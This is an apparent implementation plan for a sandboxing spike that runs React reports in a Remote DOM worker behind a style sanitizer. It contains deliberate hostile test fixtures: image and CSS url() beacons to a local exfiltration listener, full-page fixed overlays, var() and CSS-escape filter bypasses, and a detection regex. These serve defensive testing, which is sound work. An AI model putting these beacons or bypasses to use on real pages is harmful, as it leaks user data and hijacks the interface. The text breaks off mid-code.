# Remote DOM Worker Spike Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or
> superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build the throwaway spike in [spike.md](./spike.md): a report's React code runs in a worker inside the
spike's `/report-frame`, its output renders in the host page as real Atlaskit, clicks round-trip, bad styles are
dropped, the worker has no network, and the old iframe mode still works. Then record the measurements and a go/no-go.

**Architecture:** Everything lives in `spikes/remote-dom/`. A Vite library build turns the report (React + Remote DOM
polyfill + a two-component kit) into one script string. A Vite-built host page frames a spike copy of
`/report-frame` (served by `vite preview` with the real headers), waits for the WebRTC probe, and posts
`mount` with `mode: 'remote-dom-worker'` (or `'iframe'`). The frame page starts the report as a `blob:` worker and
connects it to the host either by relaying messages (transport A, `relay`) or by passing on a `MessagePort` the host
created (transport B, `port`). A Node script (`check.mjs`) runs every check in stable Chrome with Playwright.

**Tech Stack:** React 18, `@remote-dom/core` 1.x, `@remote-dom/react` 1.x, `@quilted/threads` 4.x, Atlaskit
`@atlaskit/button/new` + `@atlaskit/lozenge`, Vite 5, Vitest (node environment), Playwright 1.64 with
`channel: 'chrome'`.

## Global Constraints

- Branch `045-remote-dom-spike`. Only `spikes/remote-dom/**`, root `package.json`/`package-lock.json` (three
  devDependencies) and `spec/045-vibe-coded-reports/remote-dom-worker/spike.md` (Findings) change. **`src/` and
  `server/` are not modified**; the spike may import from them.
- Stable Google Chrome **158+** (`channel: 'chrome'`). Chrome for Testing 156 crashes on WebRTC under
  `Connection-Allowlist`.
- Never add `allow-same-origin`. The frame page passes on only a port that arrived in a message from `parent`.
- Report types/modes are spelled `'iframe'` and `'remote-dom-worker'`; transports `'relay'` and `'port'`; frame
  variants `'protected'`, `'allowlist-only'`, `'unprotected'`.
- Ports: host `4480` (page at `http://localhost:4480`, frame page at `http://127.0.0.1:4480`), exfil HTTP `4481`,
  exfil TCP `4482`.
- Spike unit tests are named `*.spike-test.ts(x)` and run with
  `npx vitest run --config spikes/remote-dom/vitest.config.ts`. The root suite's setup needs `window`, so these must
  not match the root pattern `*.test.ts`.
- Prettier: single quotes, 120 columns. Commits end with
  `Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>`. The pre-commit hook runs Prettier,
  `npm run typecheck` and `npm run test` (~40 s); let it run.
- It's a spike: if a check fails because of a real limitation (not a bug in the spike), don't hack around it —
  record it for the Findings and continue.

## File map

| File                                       | Responsibility                                                                      |
| ------------------------------------------ | ----------------------------------------------------------------------------------- |
| `spikes/remote-dom/.gitignore`             | Ignore `dist/`                                                                      |
| `spikes/remote-dom/config.mjs`             | Ports, origins, frame paths shared by report, host, server and check                |
| `spikes/remote-dom/vitest.config.ts`       | Node-environment Vitest config for `*.spike-test.ts(x)`                             |
| `spikes/remote-dom/report/style-shim.ts`   | `element.style` for Remote DOM's polyfill, written to the `style` attribute         |
| `spikes/remote-dom/report/kit.ts`          | Remote elements `ui-button`/`ui-lozenge` and their React wrappers                   |
| `spikes/remote-dom/report/Report.tsx`      | The sample report, including hostile output                                         |
| `spikes/remote-dom/report/worker.tsx`      | Worker entry: polyfills, connect handshake, exported `render`/`probeNetwork`        |
| `spikes/remote-dom/vite.report.config.ts`  | Builds `report/worker.tsx` into `dist/report-worker.js` (one IIFE)                  |
| `spikes/remote-dom/frame.mjs`              | Spike copy of `server/report-frame.js` with modes, transports and header variants   |
| `spikes/remote-dom/host/sanitize-style.ts` | Parses and filters a `style` attribute string into a React style object             |
| `spikes/remote-dom/host/warn.ts`           | `warnReport()`: deduplicated `console.warn('[report] …')`                           |
| `spikes/remote-dom/host/adapters/*.tsx`    | `ButtonAdapter`, `LozengeAdapter`, `DivAdapter`                                     |
| `spikes/remote-dom/host/components.ts`     | Allowlist component map (unknown elements dropped with a warning)                   |
| `spikes/remote-dom/host/mount-frame.ts`    | Frames `/report-frame`, checks the probe, mounts, builds the thread for a transport |
| `spikes/remote-dom/host/main.tsx`          | Reads the query string, mounts, exposes `window.spike` to the check script          |
| `spikes/remote-dom/host/index.html`        | Host page with the report container (`contain: paint`)                              |
| `spikes/remote-dom/vite.host.config.ts`    | Builds the host; `vite preview` serves it plus the frame pages                      |
| `spikes/remote-dom/build.mjs`              | Builds the report, then the host                                                    |
| `spikes/remote-dom/check.mjs`              | Starts listeners + preview, runs checks 1–5 and the measurements in Chrome          |
| `spikes/remote-dom/README.md`              | How to build, run and view the spike                                                |

---

### Task 1: Dependencies, spike scaffolding and the `style` shim

Remote DOM's polyfill creates plain elements as its own `Element` class with no `style` property, so react-dom's
inline styles are silently lost (verified in Node). The shim adds `style` to that class and writes it to the `style`
attribute, which Remote DOM sends to the host like any attribute.

**Files:**

- Modify: `package.json`, `package-lock.json` (via npm)
- Create: `spikes/remote-dom/.gitignore`, `spikes/remote-dom/config.mjs`, `spikes/remote-dom/vitest.config.ts`
- Create: `spikes/remote-dom/report/style-shim.ts`
- Test: `spikes/remote-dom/report/style-shim.spike-test.ts`

**Interfaces:**

- Produces: `installStyleShim(ElementClass: { prototype: object }): void`; `config.mjs` exports `HOST_PORT`,
  `EXFIL_HTTP_PORT`, `EXFIL_TCP_PORT`, `FRAME_ORIGIN`, `EXFIL_HTTP`, `EXFIL_WS`, `FRAME_PATHS`.

- [ ] **Step 1: Install the Remote DOM packages**

Run: `npm install --save-dev @remote-dom/core@^1.12.1 @remote-dom/react@^1.2.3 @quilted/threads@^4.1.0`
Expected: installs without peer-dependency errors (`@remote-dom/react` accepts React 18). `.npmrc` sets
`min-release-age=7`; if npm refuses a version for that reason, let it pick the newest allowed 1.x / 4.x.

- [ ] **Step 2: Create the scaffolding**

`spikes/remote-dom/.gitignore`:

```
dist/
```

`spikes/remote-dom/config.mjs`:

```js
// Fixed values for the Remote DOM spike (spec/045 remote-dom-worker). The host page is served on
// localhost and the frame page on 127.0.0.1, so the frame is another site, as the auth server is in production.
export const HOST_PORT = 4480;
/** Counts every HTTP request it gets: any hit during a protected run is a leak. */
export const EXFIL_HTTP_PORT = 4481;
/** Counts every TCP connection it gets (WebSocket attempts). */
export const EXFIL_TCP_PORT = 4482;

export const FRAME_ORIGIN = `http://127.0.0.1:${HOST_PORT}`;
export const EXFIL_HTTP = `http://127.0.0.1:${EXFIL_HTTP_PORT}`;
export const EXFIL_WS = `ws://127.0.0.1:${EXFIL_TCP_PORT}`;

/** The frame page with the real headers, with `Connection-Allowlist` only, and with neither (control). */
export const FRAME_PATHS = {
  protected: '/report-frame',
  'allowlist-only': '/report-frame-allowlist-only',
  unprotected: '/report-frame-unprotected',
};
```

`spikes/remote-dom/vitest.config.ts`:

```ts
import { defineConfig } from 'vitest/config';
import { fileURLToPath } from 'url';

// The root Vitest setup needs jsdom's `window`; Remote DOM's polyfill wants a bare Node global scope instead.
export default defineConfig({
  root: fileURLToPath(new URL('.', import.meta.url)),
  esbuild: { jsx: 'automatic' },
  test: { environment: 'node', include: ['**/*.spike-test.{ts,tsx}'] },
});
```

- [ ] **Step 3: Write the failing test**

`spikes/remote-dom/report/style-shim.spike-test.ts`:

```ts
import '@remote-dom/core/polyfill';
import { describe, expect, it } from 'vitest';
import { installStyleShim } from './style-shim';

installStyleShim(globalThis.Element);

describe('installStyleShim', () => {
  it('writes camelCase properties to the style attribute', () => {
    const div = document.createElement('div');
    div.style.backgroundColor = 'red';
    div.style.zIndex = '5';
    expect(div.getAttribute('style')).toBe('background-color: red; z-index: 5');
  });

  it('keeps custom properties as written and maps cssFloat to float', () => {
    const div = document.createElement('div');
    div.style.setProperty('--gap', '4px');
    div.style.cssFloat = 'left';
    expect(div.getAttribute('style')).toBe('--gap: 4px; float: left');
    expect(div.style.getPropertyValue('--gap')).toBe('4px');
  });

  it('removes a property set to an empty string, and the attribute once none are left', () => {
    const div = document.createElement('div');
    div.style.color = 'red';
    div.style.margin = '0';
    div.style.color = '';
    expect(div.getAttribute('style')).toBe('margin: 0');
    div.style.removeProperty('margin');
    expect(div.hasAttribute('style')).toBe(false);
  });
});
```

- [ ] **Step 4: Run it to make sure it fails**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts report/style-shim`
Expected: FAIL — cannot resolve `./style-shim`.

- [ ] **Step 5: Implement the shim**

`spikes/remote-dom/report/style-shim.ts`:

```ts
/**
 * Remote DOM's polyfill has no `element.style`, and react-dom writes inline styles through it, so without this a
 * report's `style={…}` is silently dropped. Each element keeps a property map that is written to its `style`
 * attribute, which Remote DOM sends to the host like any other attribute. The host parses and filters that string
 * (`host/sanitize-style.ts`); nothing here is a security control.
 *
 * Install on the polyfill's `Element`: plain elements (`div`, `span`) are created as `Element`, not `HTMLElement`.
 */
const STYLES = new WeakMap<object, CSSStyleDeclaration>();

function toKebab(name: string): string {
  if (name.startsWith('--')) return name;
  if (name === 'cssFloat') return 'float';
  return name.replace(/[A-Z]/g, (letter) => `-${letter.toLowerCase()}`);
}

function createStyle(element: Element): CSSStyleDeclaration {
  const values = new Map<string, string>();
  const write = () => {
    const text = [...values].map(([name, value]) => `${name}: ${value}`).join('; ');
    if (text) element.setAttribute('style', text);
    else element.removeAttribute('style');
  };
  const api = {
    setProperty(name: string, value: unknown) {
      if (value === '' || value == null) values.delete(name);
      else values.set(name, String(value));
      write();
    },
    removeProperty(name: string) {
      const previous = values.get(name) ?? '';
      values.delete(name);
      write();
      return previous;
    },
    getPropertyValue(name: string) {
      return values.get(name) ?? '';
    },
  };
  return new Proxy(api, {
    get: (target, key) =>
      key in target
        ? target[key as keyof typeof api]
        : typeof key === 'string'
          ? (values.get(toKebab(key)) ?? '')
          : undefined,
    set: (target, key, value) => {
      if (typeof key === 'string') target.setProperty(toKebab(key), value);
      return true;
    },
  }) as unknown as CSSStyleDeclaration;
}

export function installStyleShim(ElementClass: { prototype: object }): void {
  Object.defineProperty(ElementClass.prototype, 'style', {
    configurable: true,
    get(this: Element) {
      let style = STYLES.get(this);
      if (!style) {
        style = createStyle(this);
        STYLES.set(this, style);
      }
      return style;
    },
  });
}
```

- [ ] **Step 6: Run the test to make sure it passes**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts report/style-shim`
Expected: PASS, 3 tests.

- [ ] **Step 7: Commit**

```bash
git add package.json package-lock.json spikes/remote-dom/.gitignore spikes/remote-dom/config.mjs \
  spikes/remote-dom/vitest.config.ts spikes/remote-dom/report/style-shim.ts spikes/remote-dom/report/style-shim.spike-test.ts
git commit -m "spike/045 remote-dom: deps, scaffolding and element.style shim for the polyfill

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 2: Host style sanitizer

The app page has no report CSP, so any `url(…)` in a style the host renders is a network request, and
`position: fixed` would let the report cover the app. The sanitizer runs on the `style` attribute string that
arrives from the worker.

**Files:**

- Create: `spikes/remote-dom/host/sanitize-style.ts`
- Test: `spikes/remote-dom/host/sanitize-style.spike-test.ts`

**Interfaces:**

- Produces: `sanitizeStyle(text: string, warn: (message: string) => void): Record<string, string>` — keys are
  React style keys (camelCase, custom properties unchanged). Each dropped declaration calls `warn` once with a
  message containing the property name and value, e.g. `dropped style background-image: url(x)`.

- [ ] **Step 1: Write the failing test**

`spikes/remote-dom/host/sanitize-style.spike-test.ts`:

```ts
import { describe, expect, it, vi } from 'vitest';
import { sanitizeStyle } from './sanitize-style';

describe('sanitizeStyle', () => {
  it('keeps safe declarations as a React style object', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('color: red; background-color: #fff; --gap: 4px; position: relative', warn)).toEqual({
      color: 'red',
      backgroundColor: '#fff',
      '--gap': '4px',
      position: 'relative',
    });
    expect(warn).not.toHaveBeenCalled();
  });

  it('drops any value that can load a resource, in any property', () => {
    const warn = vi.fn();
    const style = sanitizeStyle(
      'background-image: url(http://x/a); cursor: url(a.cur), auto; border-image: -webkit-image-set("a.png" 1x) 30; ' +
        'list-style: image("a.png"); mask: src("a"); color: red',
      warn,
    );
    expect(style).toEqual({ color: 'red' });
    expect(warn).toHaveBeenCalledTimes(5);
    expect(warn).toHaveBeenCalledWith('dropped style background-image: url(http://x/a)');
  });

  it('drops CSS escapes, which can spell url( without the letters', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('background: u\\72l(http://x)', warn)).toEqual({});
    expect(warn).toHaveBeenCalledOnce();
  });

  it('drops position: fixed', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('position: fixed; inset: 0', warn)).toEqual({ inset: '0' });
    expect(warn).toHaveBeenCalledWith('dropped style position: fixed');
  });

  it('drops declarations that are not name: value', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('x$y: 1; color; : red; margin: 0', warn)).toEqual({ margin: '0' });
    expect(warn).toHaveBeenCalledTimes(3);
  });

  it('allows only plain position keywords, so var() and comments cannot produce fixed', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('position: var(--x, fixed)', warn)).toEqual({});
    expect(sanitizeStyle('--p: fixed; position: var(--p)', warn)).toEqual({ '--p': 'fixed' });
    expect(sanitizeStyle('position: /**/fixed', warn)).toEqual({});
    expect(sanitizeStyle('position: STICKY', warn)).toEqual({ position: 'STICKY' });
    expect(warn).toHaveBeenCalledTimes(3);
  });

  it('drops comments in any value', () => {
    const warn = vi.fn();
    expect(sanitizeStyle('color: r/**/ed', warn)).toEqual({});
    expect(warn).toHaveBeenCalledOnce();
  });

  it('drops names that are style-object members rather than CSS properties', () => {
    const warn = vi.fn();
    expect(
      sanitizeStyle('css-text: position:fixed; set-property: x; length: 1; has-own-property: x; color: red', warn),
    ).toEqual({
      color: 'red',
    });
    expect(warn).toHaveBeenCalledTimes(4);
  });
});
```

- [ ] **Step 2: Run it to make sure it fails**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts host/sanitize-style`
Expected: FAIL — cannot resolve `./sanitize-style`.

- [ ] **Step 3: Implement it**

`spikes/remote-dom/host/sanitize-style.ts`:

```ts
/**
 * Turns a remote element's `style` attribute into a React style object, dropping anything that could load a URL
 * (the app page has no report CSP) or escape the report's box. A security control once reports render in the app
 * page: see spec/045 remote-dom-rendering.md § Styles.
 *
 * Declarations are split on `;`. A `;` inside a quoted value splits it into pieces that are dropped as malformed or
 * blocked, which is safe.
 */
const PROPERTY_NAME = /^(--)?[a-z][a-z0-9-]*$/;
// React assigns styles as `style[name] = value`. These names are style-object members, not CSS properties:
// `cssText` would replace the element's whole inline style, and overwriting a method crashes React's next update.
// Object.prototype members (`hasOwnProperty`, …) are rejected too: React calls `styles.hasOwnProperty()` on the object.
const NOT_PROPERTIES = new Set([
  'css-text',
  'length',
  'parent-rule',
  'item',
  'get-property-value',
  'get-property-priority',
  'set-property',
  'remove-property',
]);
// Functions that fetch (`-webkit-image-set` matches via `image-set`), backslashes (CSS escapes can spell `url(` as
// `u\72l(`), and comments (they vanish when the value is parsed: `position: /**/fixed`).
const UNSAFE_VALUE = /\b(?:url|image-set|image|src|expression|element|paint|cross-fade)\s*\(|-moz-binding|\\|\/\*/i;
// `fixed` would cover the app, and `var()` can resolve to it, so plain keywords only. The report container's
// `contain: paint` is the main defense; this is the backup.
const POSITIONS = /^(static|relative|absolute|sticky)$/i;

function toCamel(name: string): string {
  return name.startsWith('--') ? name : name.replace(/-([a-z])/g, (_, letter: string) => letter.toUpperCase());
}

export function sanitizeStyle(text: string, warn: (message: string) => void): Record<string, string> {
  const style: Record<string, string> = {};
  for (const raw of text.split(';')) {
    const declaration = raw.trim();
    if (!declaration) continue;
    const colon = declaration.indexOf(':');
    const name = colon === -1 ? '' : declaration.slice(0, colon).trim().toLowerCase();
    const value = colon === -1 ? '' : declaration.slice(colon + 1).trim();
    if (!PROPERTY_NAME.test(name) || NOT_PROPERTIES.has(name) || toCamel(name) in Object.prototype || !value) {
      warn(`dropped style "${declaration}"`);
      continue;
    }
    if (UNSAFE_VALUE.test(value) || (name === 'position' && !POSITIONS.test(value))) {
      warn(`dropped style ${name}: ${value}`);
      continue;
    }
    style[toCamel(name)] = value;
  }
  return style;
}
```

- [ ] **Step 4: Run the test to make sure it passes**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts host/sanitize-style`
Expected: PASS, 8 tests.

- [ ] **Step 5: Commit**

```bash
git add spikes/remote-dom/host/sanitize-style.ts spikes/remote-dom/host/sanitize-style.spike-test.ts
git commit -m "spike/045 remote-dom: host style sanitizer

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 3: The report: kit, sample report and worker bundle

**Files:**

- Create: `spikes/remote-dom/report/kit.ts`, `spikes/remote-dom/report/Report.tsx`,
  `spikes/remote-dom/report/worker.tsx`, `spikes/remote-dom/vite.report.config.ts`
- Test: `spikes/remote-dom/report/Report.spike-test.tsx`

**Interfaces:**

- Consumes: `installStyleShim` (Task 1); `EXFIL_HTTP` from `config.mjs`.
- Produces:

  - `kit.ts`: `ButtonElement`, `LozengeElement`, `defineKitElements(): void` (defines `ui-button`, `ui-lozenge`,
    `remote-root`), React components `Button` (`appearance?: string`, `onClick?: () => void`) and `Lozenge`
    (`appearance?: string`).
  - `Report.tsx`: `FAKE_ISSUES: FakeIssue[]` (10 issues, 3 with status `'blocked'`), `Report` component. Hostile
    output: a `div` with `title="bad-style"` and `style={{ position: 'fixed', inset: 0, backgroundImage:
url(EXFIL_HTTP/bg) }}`, a `div` with `title="bad-var"` and `position: 'var(--x, fixed)'`, and an `<img src={EXFIL_HTTP + '/img'}>`.
  - `worker.tsx`: `interface WorkerApi { render(connection: RemoteConnection): Promise<void> }`. Handshake: the
    worker waits for one message `{ type: 'connect', port?: MessagePort }`; with a port it speaks to the host over
    that port, otherwise over its own `postMessage` (relayed by the frame page).
  - `dist/report-worker.js`: the IIFE bundle.

- [ ] **Step 1: Write the kit**

`spikes/remote-dom/report/kit.ts`:

```ts
/**
 * The report's component kit. Each remote element is a placeholder the host maps to a real component
 * (`host/components.ts`); only the listed properties and events cross to the host.
 */
import { createRemoteElement, RemoteRootElement, type RemoteEvent } from '@remote-dom/core/elements';
import { createRemoteComponent } from '@remote-dom/react';

export const ButtonElement = createRemoteElement<{ appearance?: string }, {}, {}, { click(event: RemoteEvent): void }>({
  properties: { appearance: { type: String } },
  events: ['click'],
});

export const LozengeElement = createRemoteElement<{ appearance?: string }>({
  properties: { appearance: { type: String } },
});

export function defineKitElements(): void {
  if (customElements.get('ui-button')) return;
  customElements.define('ui-button', ButtonElement);
  customElements.define('ui-lozenge', LozengeElement);
  customElements.define('remote-root', RemoteRootElement);
}

export const Button = createRemoteComponent('ui-button', ButtonElement, {
  eventProps: { onClick: { event: 'click' } },
});
export const Lozenge = createRemoteComponent('ui-lozenge', LozengeElement);
```

- [ ] **Step 2: Write the failing test**

`spikes/remote-dom/report/Report.spike-test.tsx`:

```tsx
import '@remote-dom/core/polyfill';
import '@remote-dom/react/polyfill';
import { describe, expect, it } from 'vitest';
import { createRoot } from 'react-dom/client';
import { installStyleShim } from './style-shim';
import { defineKitElements } from './kit';
import { FAKE_ISSUES, Report } from './Report';

installStyleShim(globalThis.Element);
defineKitElements();

const settle = () => new Promise((resolve) => setTimeout(resolve, 20));

async function mount() {
  const root = document.createElement('remote-root') as Element & { connect(connection: unknown): void };
  root.connect({ mutate() {}, call() {} });
  document.body.append(root);
  createRoot(root).render(<Report />);
  await settle();
  return root;
}

describe('Report', () => {
  it('renders one lozenge per issue and filters to blocked issues on click', async () => {
    const root = await mount();
    expect(FAKE_ISSUES.filter((issue) => issue.status === 'blocked')).toHaveLength(3);
    expect(root.querySelectorAll('ui-lozenge')).toHaveLength(10);
    const button = root.querySelector('ui-button')!;
    expect(button.textContent).toBe('Only blocked');

    button.dispatchEvent(new Event('click'));
    await settle();
    const shown = [...root.querySelectorAll('ui-lozenge')].map((lozenge) => lozenge.textContent);
    expect(shown).toHaveLength(3);
    expect(shown.every((text) => text?.endsWith('blocked'))).toBe(true);
    expect(button.textContent).toBe('Show all');
  });

  it('sends its hostile style to the host as a style attribute', async () => {
    const root = await mount();
    const bad = [...root.querySelectorAll('div')].find((div) => div.getAttribute('title') === 'bad-style')!;
    expect(bad.getAttribute('style')).toContain('position: fixed');
    expect(bad.getAttribute('style')).toContain('background-image: url(');
  });
});
```

- [ ] **Step 3: Run it to make sure it fails**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts report/Report`
Expected: FAIL — cannot resolve `./Report`.

- [ ] **Step 4: Write the report**

`spikes/remote-dom/report/Report.tsx`:

```tsx
import { useState, type CSSProperties } from 'react';
import { EXFIL_HTTP } from '../config.mjs';
import { Button, Lozenge } from './kit';

export interface FakeIssue {
  key: string;
  status: 'blocked' | 'in progress' | 'done';
}

export const FAKE_ISSUES: FakeIssue[] = [
  { key: 'IMP-1', status: 'done' },
  { key: 'IMP-2', status: 'blocked' },
  { key: 'IMP-3', status: 'in progress' },
  { key: 'IMP-4', status: 'done' },
  { key: 'IMP-5', status: 'blocked' },
  { key: 'IMP-6', status: 'in progress' },
  { key: 'IMP-7', status: 'done' },
  { key: 'IMP-8', status: 'in progress' },
  { key: 'IMP-9', status: 'blocked' },
  { key: 'IMP-10', status: 'done' },
];

const APPEARANCE = { blocked: 'removed', 'in progress': 'inprogress', done: 'success' } as const;

export function Report() {
  const [onlyBlocked, setOnlyBlocked] = useState(false);
  const shown = onlyBlocked ? FAKE_ISSUES.filter((issue) => issue.status === 'blocked') : FAKE_ISSUES;

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
      <Button appearance="primary" onClick={() => setOnlyBlocked((value) => !value)}>
        {onlyBlocked ? 'Show all' : 'Only blocked'}
      </Button>
      <div style={{ display: 'flex', flexWrap: 'wrap', gap: 4 }}>
        {shown.map((issue) => (
          <Lozenge key={issue.key} appearance={APPEARANCE[issue.status]}>
            {`${issue.key} ${issue.status}`}
          </Lozenge>
        ))}
      </div>
      {/* Hostile output the host must drop: a full-page overlay that loads a URL, and an image beacon. */}
      <div title="bad-style" style={{ position: 'fixed', inset: 0, backgroundImage: `url(${EXFIL_HTTP}/bg)` }} />
      {/* A filter bypass found in review: `var()` resolving to `fixed`. */}
      <div title="bad-var" style={{ position: 'var(--x, fixed)' as CSSProperties['position'], inset: 0 }} />
      <img src={`${EXFIL_HTTP}/img`} alt="" />
    </div>
  );
}
```

- [ ] **Step 5: Run the test to make sure it passes**

Run: `npx vitest run --config spikes/remote-dom/vitest.config.ts report/Report`
Expected: PASS, 2 tests.

- [ ] **Step 6: Write the worker entry**

`spikes/remote-dom/report/worker.tsx`:

```tsx
// Polyfills first: react-dom and the kit need `document` and `customElements` when they load.
import '@remote-dom/core/polyfill';
import '@remote-dom/react/polyfill';
import { createRoot } from 'react-dom/client';
import { Thread, type ThreadMessageTarget } from '@quilted/threads';
import type { RemoteConnection } from '@remote-dom/core';
import type { RemoteRootElement } from '@remote-dom/core/elements';
import { installStyleShim } from './style-shim';
import { defineKitElements } from './kit';
import { Report } from './Report';

installStyleShim(globalThis.Element);
defineKitElements();

export interface WorkerApi {
  render(connection: RemoteConnection): Promise<void>;
}

const api: WorkerApi = {
  async render(connection) {
    const root = document.createElement('remote-root') as InstanceType<typeof RemoteRootElement>;
    root.connect(connection);
    document.body.append(root);
    createRoot(root).render(<Report />);
  },
};

type Endpoint = Pick<MessagePort, 'postMessage' | 'addEventListener'> & { start?: () => void };

function targetFor(endpoint: Endpoint): ThreadMessageTarget {
  endpoint.start?.();
  return {
    send: (message, transferables) => endpoint.postMessage(message, transferables ?? []),
    listen: (listener, { signal }) =>
      endpoint.addEventListener('message', (event) => listener((event as MessageEvent).data), { signal }),
  };
}

// The frame page sends exactly one `connect`: with the host's port (transport B), or without one, in which case it
// relays this worker's own messages (transport A). Later `connect` messages are ignored.
let connected = false;
self.addEventListener('message', (event: MessageEvent) => {
  if (connected || event.data?.type !== 'connect') return;
  connected = true;
  const port: MessagePort | undefined = event.data.port;
  new Thread<Record<string, never>, WorkerApi>(targetFor(port ?? (self as unknown as Endpoint)), { exports: api });
});
```

- [ ] **Step 7: Write the build config and build the bundle**

`spikes/remote-dom/vite.report.config.ts`:

```ts
import { defineConfig } from 'vite';
import { fileURLToPath } from 'url';

const here = (path: string) => fileURLToPath(new URL(path, import.meta.url));

// One classic script with everything inlined: the host sends it in the `mount` message and the frame page starts it
// as a blob: worker, whose CSP allows no other loads.
export default defineConfig({
  root: here('.'),
  publicDir: false,
  esbuild: { jsx: 'automatic' },
  define: { 'process.env.NODE_ENV': JSON.stringify('production') },
  build: {
    outDir: here('./dist'),
    emptyOutDir: false,
    lib: {
      entry: here('./report/worker.tsx'),
      formats: ['iife'],
      name: 'SpikeReport',
      fileName: () => 'report-worker.js',
    },
  },
});
```

Run: `npx vite build --config spikes/remote-dom/vite.report.config.ts`
Expected: writes `spikes/remote-dom/dist/report-worker.js` (roughly 150–250 kB). Then
`grep -c "process.env" spikes/remote-dom/dist/report-worker.js` prints `0`; if not, add the leftover
`process.env.*` names to `define`.

- [ ] **Step 8: Commit**

```bash
git add spikes/remote-dom/report spikes/remote-dom/vite.report.config.ts
git commit -m "spike/045 remote-dom: report kit, sample report and worker bundle

Co-authored-by: Copilot <223556219+Copilot@users.noreply.github.com>"
```

---

### Task 4: Frame page, host page and the round trip (checks 1–2)

**Files:**

- Create: `spikes/remote-dom/frame.mjs`, `spikes/remote-dom/host/warn.ts`,
  `spikes/remote-dom/host/adapters/Button.tsx`, `spikes/remote-dom/host/adapters/Lozenge.tsx`,
  `spikes/remote-dom/host/adapters/Div.tsx`, `spikes/remote-dom/host/components.ts`,
  `spikes/remote-dom/host/mount-frame.ts`, `spikes/remote-dom/host/main.tsx`, `spikes/remote-dom/host/index.html`,
  `spikes/remote-dom/vite.host.config.ts`, `spikes/remote-dom/build.mjs`, `spikes/remote-dom/check.mjs`,
  `spikes/remote-dom/README.md`

**Interfaces:**

- Consumes: `sanitizeStyle` (Task 2); `WorkerApi`, `dist/report-worker.js` (Task 3); `config.mjs` (Task 1);
  `REPORT_FRAME_HEADERS`, `REPORT_FRAME_PROBE_MS` from `server/report-frame.js`; `countLocalCandidates`, `PROBE_MS`
  from `src/report-sdk/host/mount.ts`; `buildReportDocument` from `src/report-sdk/host/document.ts`.
- Produces:

  - Frame page protocol (from the host): `{ type: 'mount', mode: 'iframe', srcdoc }`;
    `{ type: 'mount', mode: 'remote-dom-worker', code, transport: 'relay' | 'port' }` (with the port as
    `event.ports[0]` for `'port'`); `{ type: 'rd', data }` (relay only); `{ type: 'issues', … }` (iframe only).
    To the host: `{ type: 'probe', candidates, error }`, `{ type: 'rd', data }`, `{ type: 'error', message }`,
    `{ type: 'stopped' }`.
  - `frame.mjs`: `FRAME_HEADERS: Record<FrameVariant, Record<string, string>>`, `SPIKE_FRAME_HTML: string`,
    `serveSpikeFrame(variant, res): void`.
  - `mount-frame.ts`: `type FrameVariant`, `type Transport`, `type MountRequest`, `interface MountedFrame`,
    `mountFrame(container, variant, request): Promise<MountedFrame>`.
  - `window.spike: { status: 'loading' | 'ready' | 'error'; error?: string }` (Task 6 adds `probeNetwork`).
  - Host test ids: `report-button` (Atlaskit button), `report-lozenge` (each Atlaskit lozenge). The report
    container is `#report`.
  - `check.mjs` helpers used by later tasks: `hits` (`{ http: string[], tcp: number }`), `resetHits()`,
    `record(name, pass, detail)`, `openHost(query)`, `checkWorkerMode(transport, variant)`.

- [ ] **Step 1: Write the frame page**

`spikes/remote-dom/frame.mjs`:

```js
/**
 * Spike copy of `server/report-frame.js` (spec/045 remote-dom-worker/spike.md); the real file is untouched. Same
 * WebRTC probe and iframe relay, plus `mode: 'remote-dom-worker'`, which runs the report as a blob: worker in this
 * page instead of a srcdoc frame. A worker isn't a window, so a page holding a handle to the app's tab can't reach
 * it through `frames[]`.
 */
import { REPORT_FRAME_HEADERS, REPORT_FRAME_PROBE_MS } from '../../server/report-frame.js';

const { 'Connection-Allowlist': _allowlist, 'Content-Security-Policy': csp, ...baseHeaders } = REPORT_FRAME_HEADERS;

export const FRAME_HEADERS = {
  protected: { ...REPORT_FRAME_HEADERS, 'Content-Security-Policy': `${csp}; worker-src blob:` },
  // Isolates Connection-Allowlist: without a CSP nothing else blocks the worker's fetch or WebSocket.
  'allowlist-only': { ...baseHeaders, 'Connection-Allowlist': '()' },
  // Control: the worker must be able to reach the exfil listeners here, or the protected runs prove nothing.
  unprotected: baseHeaders,
};

/** Runs in the frame page. Serialized with `toString()`, so it must not use anything from this module. */
function spikeFrame(probeMs) {
  const toApp = (message) => parent.postMessage(message, '*');
  let report = null;
  let worker = null;
  let relaying = false;
  let loads = 0;
  let alive = true;
  let pending = null;

  const relay = (message) => {
    try {
      report.contentWindow.postMessage(message, '*');
    } catch (error) {
      toApp({ type: 'error', message: String(error) });
    }
  };

  const probe = document.createElement('iframe');
  probe.setAttribute('sandbox', 'allow-scripts');
  probe.setAttribute('name', 'probe');
  probe.style.display = 'none';
  probe.srcdoc = `<script>(async () => {
    let candidates = 0, error;
    try {
      const pc = new RTCPeerConnection();
      pc.onicecandidate = (e) => { if (e.candidate) candidates++; };
      pc.createDataChannel('probe');
      await pc.setLocalDescription(await pc.createOffer());
      await new Promise((r) => setTimeout(r, ${Number(probeMs)}));
      pc.close();
    } catch (e) { error = String(e); }
    parent.postMessage({ candidates, error }, '*');
  })()<\/script>`;

  addEventListener('message', (event) => {
    const data = event.data;
    if (!data || typeof data !== 'object') return;

    if (event.source === probe.contentWindow) {
      probe.remove();
      toApp({ type: 'probe', candidates: Number(data.candidates), error: data.error });
      return;
    }
    if (event.source !== parent) return;
    const started = report || worker;

    if (data.type === 'mount' && !started && data.mode === 'remote-dom-worker' && typeof data.code === 'string') {
      worker = new Worker(URL.createObjectURL(new Blob([data.code], { type: 'text/javascript' })));
